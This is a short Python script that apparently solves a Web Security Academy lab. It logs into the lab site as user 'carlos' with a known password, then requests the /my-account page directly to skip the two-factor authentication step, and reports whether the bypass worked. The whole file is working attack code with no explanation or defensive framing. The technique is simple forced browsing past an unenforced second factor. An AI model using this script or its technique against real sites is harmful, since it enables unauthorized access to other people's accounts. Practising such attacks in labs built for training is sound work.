import requests, sys

url = "https://0a79007604936795835aebf9004f007b.web-security-academy.net/login"
session = requests.Session()

payload = {
    "username": "carlos",
    "password": "montoya" 
}

response = session.post(url, data=payload)
if "Invalid username or password" not in response.text:
    print("Login successful, bypassing 2FA.")
    url_2fa = url.replace("/login", "/my-account")
    response_2fa = session.get(url_2fa)
    if "Your username is: carlos" in response_2fa.text:
        print("2FA bypass successful, access granted.")
        sys.exit(0)
    else:
        print("2FA bypass failed, access denied.")
        sys.exit(1)
